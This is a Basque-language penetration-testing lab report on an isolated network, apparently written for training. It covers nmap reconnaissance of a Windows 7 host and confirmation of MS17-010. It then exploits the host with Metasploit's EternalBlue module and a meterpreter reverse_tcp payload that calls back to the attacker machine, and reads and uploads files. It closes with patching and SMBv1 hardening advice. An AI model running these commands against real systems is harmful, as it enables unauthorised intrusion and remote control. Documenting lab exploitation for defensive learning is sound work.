# HACK - Hacking Etikoa eta Segurtasun Auditoria

## Sarrera

Dokumentu honetan gure enpresaren barne *pentesting* laborategian egindako segurtasun-auditoria jasotzen dugu. Laborategi isolatu batean Windows 7 makina baten aurkako sartze-proba (*pentesting*) bat egin dugu, ustiapen arrakastatsua lortu arte, eta egindako guztia txosten tekniko honetan dokumentatu dugu: makinak, sare-konfigurazioa, auditoriaren hiru faseak, ustiapena, post-ustiapena eta defentsa-neurriak.

### Laborategiko makinak

Proba egiteko hiru makina erabili ditugu, sare isolatu batean (`10.0.2.0/24`, Interneterako irteerarik gabe):

| Makina | IP helbidea | Rola |
| :--- | :--- | :--- |
| Kali Linux | `10.0.2.15` | Erasotzailea (auditorea) |
| Metasploitable | `10.0.2.3` | Helburu ahula (Linux) |
| Windows 7 | `10.0.2.5` | Helburu nagusia (makina ahula) |

Makina bakoitzaren IParen egiaztapena:

![Kali Linux: ip a](irudiak/hack/01_kali_ip.png)

![Metasploitable: ip a](irudiak/hack/02_metasploitable_ip.png)

![Windows 7: ipconfig](irudiak/hack/03_windows_ipconfig.png)

---

## 1. Makina Ahularen Aurre-azterketa (Target Recon)

`nmap -sV -p- 10.0.2.5` komandoarekin Windows 7 makinaren ataka irekiak eta zerbitzuen bertsioak aztertu ditugu:

```bash
nmap -sV -p- 10.0.2.5
```

![Nmap: Windows 7 ataka irekiak](irudiak/hack/04_nmap_portuak.png)

Atakak aztertu ondoren, interes bereziko ataka hauek identifikatu ditugu, ahultasun potentzialekin:

| Ataka | Zerbitzua | Arrisku potentziala |
| :---: | :--- | :--- |
| **135/tcp** | MSRPC | Erabiltzaileak, taldeak eta partekatutako karpetak zerrendatu daitezke (enumerazioa) |
| **139/tcp** | NetBIOS-SSN | Bigarren planoko lanak (adib. inprimaketa) manipulatu daitezke; erroreen bidez administratzaile-mailako komandoak injektatzeko aukera |
| **445/tcp** | Microsoft-DS (SMB) | **Urruneko sarbidearen ahultasuna** (SMBv1), ustiapenerako sarbide-bide nagusia |

---

## 2. Kutxa Zuriko (White Box) Ahultasun Auditoria

Auditoria hiru fasetan antolatu dugu:

```mermaid
flowchart LR
    F1["1. Fasea: Informazio bilketa"] --> F2["2. Fasea: Eskaneoa"]
    F2 --> F3["3. Fasea: Ahultasun analisia"]
```

### 2.1. 1. Fasea: Informazio Bilketa (Reconnaissance)

`sudo nmap -sn 10.0.2.0/24` komandoarekin sareko host aktiboak aurkitu ditugu. MAC helbideen bidez makina bakoitza identifikatu da: `10.0.2.3` Metasploitablea, `10.0.2.5` Windows 7 eta `10.0.2.15` Kali Linux.

```bash
sudo nmap -sn 10.0.2.0/24
```

![Nmap: sareko host aktiboak](irudiak/hack/05_nmap_host_bilaketa.png)

### 2.2. 2. Fasea: Eskaneoa (Scanning)

`nmap -sS -sV -O -p- 10.0.2.5` eskaneo sakon batekin, ataka irekiez gain **sistema eragilea** ere detektatu dugu: Microsoft Windows 7 / 2008, `445` ataka irekiarekin.

```bash
nmap -sS -sV -O -p- 10.0.2.5
```

![Nmap: sistema eragilearen detekzioa](irudiak/hack/06_nmap_os_eskaneoa.png)

### 2.3. 3. Fasea: Ahultasunen Analisia

`nmap --script vuln 10.0.2.5` komandoarekin ahultasun ezagunak egiaztatu ditugu. Emaitzak **MS17-010** ahultasuna baieztatzen du: *Remote Code Execution vulnerability in Microsoft SMBv1 servers* (**CVE-2017-0143**), larritasun **ALTUA (HIGH)**.

```bash
nmap --script vuln 10.0.2.5
```

![Nmap: MS17-010 ahultasuna (VULNERABLE)](irudiak/hack/07_nmap_vuln_ms17010.png)

| Makina | Ahultasuna | CVE | Larritasuna | Eragina |
| :--- | :--- | :--- | :---: | :--- |
| `10.0.2.5` | SMBv1 RCE (EternalBlue) | CVE-2017-0143 (MS17-010) | **KRITIKOA (9.3)** | Urrunetik kode arbitrarioa exekutatzea SYSTEM pribilegioekin |

---

## 3. Pentesting: Ustiapena eta Post-Ustiapena

### 3.1. Kontzeptuak

* **Ustiapena (Exploitation):** sisteman identifikatutako ahultasuna (SMBv1 / MS17-010) baliatuz baimendu gabeko sarbidea lortzeko fasea.
* **Post-Ustiapena (Post-Exploitation):** sistemara sartu ondoren egindako jarduerak: fitxategiak irakurtzea, informazioa ateratzea eta fitxategiak igotzea.

### 3.2. Exploitaren Konfigurazioa

Ustiapena **Metasploit**-ekin egin dugu. `msfconsole`-n sartuta, `ms17_010_eternalblue` exploitaren rutabidea ezarri dugu, eta parametroak konfiguratu:

```bash
msfconsole
use exploit/windows/smb/ms17_010_eternalblue
set RHOST 10.0.2.5          # Windows 7 (helburua)
set LHOST 10.0.2.15         # Kali Linux (erasotzailea)
set PAYLOAD windows/x64/meterpreter/reverse_tcp
```

![Metasploit: exploitaren konfigurazioa](irudiak/hack/08_msfconsole_konfig.png)

### 3.3. Ustiapenaren Exekuzioa (Arrakastatsua)

Dena prest egonda, `run` komandoarekin exploita abiarazi dugu. EternalBlue arrakastaz gauzatu da (`WIN`) eta **Meterpreter saioa** ireki da Windows 7 makinaren barruan:

```bash
run
```

![EternalBlue: ustiapena eta Meterpreter saioa](irudiak/hack/09_exploit_meterpreter.png)

> **Emaitza:** `Meterpreter session 1 opened (10.0.2.15:4444 -> 10.0.2.5:49159)`. Urrunetik Windows 7 makinaren kontrol osoa (SYSTEM pribilegioak) eskuratu da.

### 3.4. Post-Ustiapena: Froga Praktikoak

Windowsaren barruan egonda, bi proba egin ditugu:

**1) Fitxategiak irakurtzea.** `cat` komandoarekin eta rutabidea emanda, Windowsaren barruko fitxategi baten edukia irakurri dugu:

```bash
cat C:\\Users\\vboxuser\\Desktop\\Jagoba\\Kaixo.txt
# Emaitza: "Kaixo Nire Izena Jagoba da."
```

![Meterpreter: fitxategia irakurtzea (cat)](irudiak/hack/10_meterpreter_cat.png)

![Windows 7 mahaigaina: Kaixo.txt fitxategia](irudiak/hack/11_windows_desktop_kaixo.png)

**2) Fitxategiak igotzea.** `upload` komandoarekin Kali makinako fitxategi bat Windowsera igo dugu, jatorri- eta helburu-rutabideak zehaztuta:

```bash
upload /home/kali/Desktop/Jokin C:\\Users\\vboxuser\\Desktop\\Jokin
```

![Meterpreter: fitxategia igotzea (upload)](irudiak/hack/12_meterpreter_upload.png)

![Windows 7 mahaigaina: igotako Jokin fitxategia](irudiak/hack/13_windows_desktop_jokin.png)

> Ikus daitekeenez, fitxategia ongi igotzen da Windowsaren mahaigainera, baimendu gabeko idazketa-sarbidea frogatuz.

---

## 4. Ondorioak eta Defentsa Neurriak

**MS17-010** ahultasunaren aurrean Windows 7 makina ahula dela baieztatu da, eta **EternalBlue** bidez SYSTEM pribilegioak lortu dira urrunetik. Honako hauek dira gomendatzen diren defentsa-neurriak:

1. **MS17-010 adabakia** aplikatzea (Microsoft segurtasun-eguneratzea).
2. **SMBv1 desgaitzea**, protokolo zahar eta ahula baita.
3. **Pasahitz sendoak** eta administrazio-kontuen kudeaketa egokia.
4. **Sare-segmentazioa:** makina kritikoak barne-sarean isolatzea eta Internetetik SMB atakak (135, 139, 445) ez zabaltzea.
5. **Monitorizazioa eta IDSa:** SMB trafiko anomaloa eta ustiapen-saiakerak detektatzeko alertak konfiguratzea.

> **Oharra:** auditoria hau barne-laborategi isolatuan egin da, baimenarekin eta ikaskuntza-helburuekin. Barne-sarea erabiltzea gomendatzen da honelako probetarako, inoiz ez produkzio-ingurunean.
